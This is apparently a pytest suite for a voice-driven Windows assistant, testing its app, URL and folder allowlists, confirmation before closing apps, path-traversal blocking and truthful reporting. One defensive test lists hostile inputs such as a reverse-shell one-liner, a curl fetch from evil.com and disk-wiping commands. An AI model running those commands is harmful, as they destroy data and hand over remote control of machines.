"""
NYRA — PHASE 4: JARVIS COMPUTER CONTROL TEST SUITE

Comprehensive tests for safe, allowlisted Windows PC control:
- Typed ComputerAction abstraction layer (ComputerActionType, ComputerAction, ComputerActionResult, ComputerActionExecutor)
- Allowlisted application launch & blocking of unallowlisted apps
- Strict confirmation gating for application closing (close_application is CONFIRM_REQUIRED)
- Application focus & window switching
- Approved folder opening & path traversal prevention
- Approved file opening with path containment
- Allowlisted browser URL navigation & blocking of unallowlisted domains
- Read-only system status diagnostics (CPU, RAM, disk, battery, active window)
- Prohibition of arbitrary shell execution from voice or AI
- Truthful reporting of execution outcomes
- HUD status integration
"""
from __future__ import annotations

import re
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
from fastapi.testclient import TestClient

from app.ai.commands import COMMAND_REGISTRY, CommandContext
from app.ai.orchestrator import (
    CommandResult,
    default_context,
    execute_command,
    find_command,
    resolve_pending_confirmation,
)
from app.core.config import settings
from app.core.system_status import format_system_status_spoken, get_system_status
from app.dashboard.server import app
from app.security.confirmation import (
    get_confirmation_store,
    reset_confirmation_store,
)
from app.security.permissions import DEFAULT_TOOL_LEVELS, PermissionLevel
from app.windows.actions import (
    ComputerAction,
    ComputerActionResult,
    ComputerActionType,
    get_action_executor,
)
from app.windows.launcher import (
    APP_ALLOWLIST,
    close_application,
    focus_application,
    get_active_window_title,
    is_app_running,
    launch_application_verified,
    open_application,
    open_folder,
)


@pytest.fixture(autouse=True)
def _reset_state():
    reset_confirmation_store()
    yield
    reset_confirmation_store()


def _auth():
    return {"Authorization": f"Bearer {settings.dashboard_token}"}


# =====================================================================
# 1. Typed ComputerAction Layer & Executor Validation
# =====================================================================

def test_action_executor_allowlist_validation():
    executor = get_action_executor()

    # Allowlisted app
    action = ComputerAction(
        action_type=ComputerActionType.OPEN_APP,
        target="chrome",
        permission_level=PermissionLevel.SAFE,
    )
    valid, reason = executor.validate_action(action)
    assert valid is True
    assert reason == ""

    # Unallowlisted app blocked
    bad_action = ComputerAction(
        action_type=ComputerActionType.OPEN_APP,
        target="malicious_exe",
        permission_level=PermissionLevel.SAFE,
    )
    valid, reason = executor.validate_action(bad_action)
    assert valid is False
    assert "not in the approved application allowlist" in reason


def test_action_executor_blocks_unallowlisted_urls():
    executor = get_action_executor()

    # Allowlisted site key
    action = ComputerAction(
        action_type=ComputerActionType.OPEN_URL,
        target="chatgpt",
        permission_level=PermissionLevel.LOW_RISK,
    )
    valid, _ = executor.validate_action(action)
    assert valid is True

    # Allowlisted domain
    action_domain = ComputerAction(
        action_type=ComputerActionType.OPEN_URL,
        target="https://www.youtube.com/watch?v=123",
        permission_level=PermissionLevel.LOW_RISK,
    )
    valid, _ = executor.validate_action(action_domain)
    assert valid is True

    # Unapproved domain blocked
    bad_url = ComputerAction(
        action_type=ComputerActionType.OPEN_URL,
        target="https://unapproved-malicious-site.com",
        permission_level=PermissionLevel.LOW_RISK,
    )
    valid, reason = executor.validate_action(bad_url)
    assert valid is False
    assert "not in the approved browser allowlist" in reason


def test_action_executor_blocks_unapproved_folder_locations():
    executor = get_action_executor()

    # Approved location
    action = ComputerAction(
        action_type=ComputerActionType.OPEN_FOLDER,
        target="downloads",
        permission_level=PermissionLevel.LOW_RISK,
    )
    valid, _ = executor.validate_action(action)
    assert valid is True

    # Cyber singh location
    action_cs = ComputerAction(
        action_type=ComputerActionType.OPEN_FOLDER,
        target="cyber_singh",
        permission_level=PermissionLevel.LOW_RISK,
    )
    valid, _ = executor.validate_action(action_cs)
    assert valid is True

    # Arbitrary system folder blocked
    bad_folder = ComputerAction(
        action_type=ComputerActionType.OPEN_FOLDER,
        target="windows_system32",
        parameters={"location": "c:/windows/system32"},
        permission_level=PermissionLevel.LOW_RISK,
    )
    valid, reason = executor.validate_action(bad_folder)
    assert valid is False
    assert "not in approved folders list" in reason


def test_action_executor_history_and_last_action():
    executor = get_action_executor()
    action = ComputerAction(
        action_type=ComputerActionType.SYSTEM_STATUS,
        target="system",
        permission_level=PermissionLevel.SAFE,
    )
    res = executor.execute(action)
    assert res.ok is True
    assert executor.get_last_action() == res
    assert res in executor.get_history()
    d = res.to_dict()
    assert d["ok"] is True
    assert d["action_type"] == "SYSTEM_STATUS"


# =====================================================================
# 2. Application Control & Allowlist Enforcement
# =====================================================================

def test_app_allowlist_contains_required_apps():
    required = {"chrome", "vscode", "notepad", "calculator", "spotify", "explorer", "terminal", "settings", "davinci"}
    for app_name in required:
        assert app_name in APP_ALLOWLIST, f"{app_name} missing from APP_ALLOWLIST"


def test_open_spotify_command_dispatches():
    cmd, match = find_command("open spotify")
    assert cmd is not None
    assert cmd.name == "open_spotify"

    cmd_hi, match_hi = find_command("spotify kholo")
    assert cmd_hi is not None
    assert cmd_hi.name == "open_spotify"


def test_focus_application_command_matching():
    cmd, match = find_command("switch to chrome")
    assert cmd is not None
    assert cmd.name == "focus_application"
    assert match.group("app") == "chrome"

    cmd2, match2 = find_command("focus vscode window")
    assert cmd2 is not None
    assert cmd2.name == "focus_application"
    assert match2.group("app") == "vscode"

    cmd3, match3 = find_command("spotify samne le aao")
    assert cmd3 is not None
    assert cmd3.name == "focus_application"
    assert match3.group("app2") == "spotify"


def test_focus_application_truthful_failure_when_not_running():
    ctx = default_context()
    ctx.app_focus = MagicMock(return_value=False)
    res = execute_command("switch to notepad", context=ctx)
    assert res.ok is False
    assert "nahi" in res.error.lower() or "open nahi" in res.error.lower()


def test_focus_application_success():
    ctx = default_context()
    ctx.app_focus = MagicMock(return_value=True)
    res = execute_command("switch to chrome", context=ctx)
    assert res.ok is True
    assert "screen te le aandi hai" in res.response or "open" in res.response


# =====================================================================
# 3. Application Close Safety & Strict Confirmation Gating
# =====================================================================

def test_close_application_permission_is_confirm_required():
    for cmd in COMMAND_REGISTRY:
        if cmd.name == "close_application":
            assert cmd.permission == PermissionLevel.CONFIRM_REQUIRED
            break
    else:
        pytest.fail("close_application not found in COMMAND_REGISTRY")
    assert DEFAULT_TOOL_LEVELS["close_application"] == PermissionLevel.CONFIRM_REQUIRED


def test_close_application_voice_prompt_requires_confirmation():
    ctx = default_context()
    ctx.app_close = MagicMock(return_value=True)
    res = execute_command("close chrome", context=ctx)
    ctx.app_close.assert_not_called()
    assert res.ok is True
    assert 'say "yes" to confirm' in res.response.lower()

    store = get_confirmation_store()
    pending = store.get()
    assert pending is not None
    assert pending.command.name == "close_application"


def test_close_application_executes_only_after_confirmation():
    ctx = default_context()
    ctx.app_close = MagicMock(return_value=True)
    res1 = execute_command("close notepad", context=ctx)
    assert 'say "yes" to confirm' in res1.response.lower()
    ctx.app_close.assert_not_called()

    res2 = execute_command("yes", context=ctx)
    ctx.app_close.assert_called_once_with("notepad")
    assert res2.ok is True
    assert "band ho gaya" in res2.response.lower() or "closed" in res2.response.lower()


def test_close_application_cancels_on_no():
    ctx = default_context()
    ctx.app_close = MagicMock(return_value=True)
    execute_command("close chrome", context=ctx)
    res_cancel = execute_command("no", context=ctx)
    ctx.app_close.assert_not_called()
    assert res_cancel.ok is True
    assert "cancelled" in res_cancel.response.lower() or "cancel" in res_cancel.response.lower()
    assert get_confirmation_store().get() is None


def test_saying_yes_without_pending_confirmation_does_nothing():
    ctx = default_context()
    reset_confirmation_store()
    res = execute_command("yes", context=ctx)
    assert res.ok is True
    assert "nothing waiting for confirmation" in res.response.lower()


# =====================================================================
# 4. Approved Folder & File Control
# =====================================================================

def test_open_project_folder_command():
    cmd, match = find_command("open project folder")
    assert cmd is not None
    assert cmd.name == "open_project_folder"

    cmd2, match2 = find_command("nyra project folder kholo")
    assert cmd2 is not None
    assert cmd2.name == "open_project_folder"


def test_open_approved_file_matching():
    cmd, match = find_command("open file notes.txt in documents")
    assert cmd is not None
    assert cmd.name == "open_approved_file"
    assert match.group("filename") == "notes.txt"
    assert match.group("location") == "documents"


def test_open_approved_file_prevents_path_traversal(tmp_path):
    from app.files.tools import open_approved_file
    with patch("app.files.tools._approved_folders") as mock_folders:
        mock_folders.return_value = {"downloads": tmp_path}
        with pytest.raises(Exception):
            open_approved_file("downloads", "../secret.txt")


def test_open_approved_file_success(tmp_path):
    from app.files.tools import open_approved_file
    sample_file = tmp_path / "sample.txt"
    sample_file.write_text("hello", encoding="utf-8")
    with patch("app.files.tools._approved_folders") as mock_folders:
        mock_folders.return_value = {"downloads": tmp_path}
        # Pin the Windows branch (the real target) -- elsewhere the code
        # would run xdg-open/open for real.
        with patch("sys.platform", "win32"), patch("os.startfile", create=True) as mock_startfile:
            opened = open_approved_file("downloads", "sample.txt")
            assert opened == sample_file
            mock_startfile.assert_called_once_with(str(sample_file))


# =====================================================================
# 5. Approved Browser Control
# =====================================================================

def test_open_chatgpt_command():
    cmd, match = find_command("open chatgpt")
    assert cmd is not None
    assert cmd.name == "open_chatgpt"

    cmd2, match2 = find_command("chatgpt kholo")
    assert cmd2 is not None
    assert cmd2.name == "open_chatgpt"


def test_open_fiverr_command():
    cmd, match = find_command("open fiverr")
    assert cmd is not None
    assert cmd.name == "open_fiverr"


def test_chatgpt_is_in_browser_allowlist():
    from app.browser.tools import BROWSER_SITE_ALLOWLIST
    assert "chatgpt" in BROWSER_SITE_ALLOWLIST
    assert "chatgpt.com" in BROWSER_SITE_ALLOWLIST["chatgpt"]


# =====================================================================
# 6. System Status & Diagnostics (Read-Only)
# =====================================================================

def test_system_status_includes_active_window():
    st = get_system_status()
    assert "active_window" in st
    assert isinstance(st["active_window"], str)


def test_format_system_status_spoken():
    fake_st = {
        "cpu_percent": 15.5,
        "ram_percent": 45.2,
        "disk_percent": 60.0,
        "battery": {"percent": 85, "plugged_in": True},
        "active_window": "Visual Studio Code",
    }
    spoken = format_system_status_spoken(fake_st)
    assert "CPU 15.5 percent" in spoken
    assert "memory 45.2 percent" in spoken
    assert "battery 85 percent" in spoken


def test_get_active_window_title_safe_fallback():
    title = get_active_window_title()
    assert isinstance(title, str)


# =====================================================================
# 7. Arbitrary Shell & Script Execution Prohibition
# =====================================================================

def test_voice_command_never_executes_arbitrary_shell():
    malicious_inputs = [
        "dir c:\\",
        "format c:",
        "rm -rf /",
        "powershell -c Get-Process",
        "cmd.exe /c calc",
        "curl http://evil.com/payload.bat",
        "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1",
        "shutdown -s -t 0",
        "del /f /q *.*",
    ]
    for inp in malicious_inputs:
        cmd, _ = find_command(inp)
        if cmd is not None:
            assert cmd.name not in ("execute_shell", "run_bash", "run_cmd", "eval")


# =====================================================================
# 8. Truthful Execution & HUD Telemetry
# =====================================================================

def test_truthful_reporting_on_already_running_app():
    executor = get_action_executor()
    action = ComputerAction(
        action_type=ComputerActionType.OPEN_APP,
        target="chrome",
        permission_level=PermissionLevel.SAFE,
    )
    with patch("app.windows.launcher.launch_application_verified") as mock_launch:
        mock_launch.return_value = {
            "application": "chrome",
            "outcome": "already_running",
            "verified": True,
        }
        res = executor.execute(action)
        assert res.ok is True
        assert "pehla hi open hai" in res.message or "already" in res.message


def test_truthful_reporting_on_close_when_not_running():
    ctx = default_context()
    ctx.app_close = MagicMock(return_value=False)
    cmd, match = find_command("close chrome")
    msg = cmd.handle(match, ctx)
    assert "pehla hi band hai" in msg


def test_hud_status_endpoint_exposes_last_computer_action():
    client = TestClient(app)
    executor = get_action_executor()
    action = ComputerAction(
        action_type=ComputerActionType.SYSTEM_STATUS,
        target="system",
        permission_level=PermissionLevel.SAFE,
    )
    executor.execute(action)

    resp = client.get("/api/status", headers=_auth())
    assert resp.status_code == 200
    data = resp.json()
    assert "last_computer_action" in data
    assert data["last_computer_action"] is not None
    assert data["last_computer_action"]["action_type"] == "SYSTEM_STATUS"
    assert "system" in data
    assert "active_window" in data["system"]
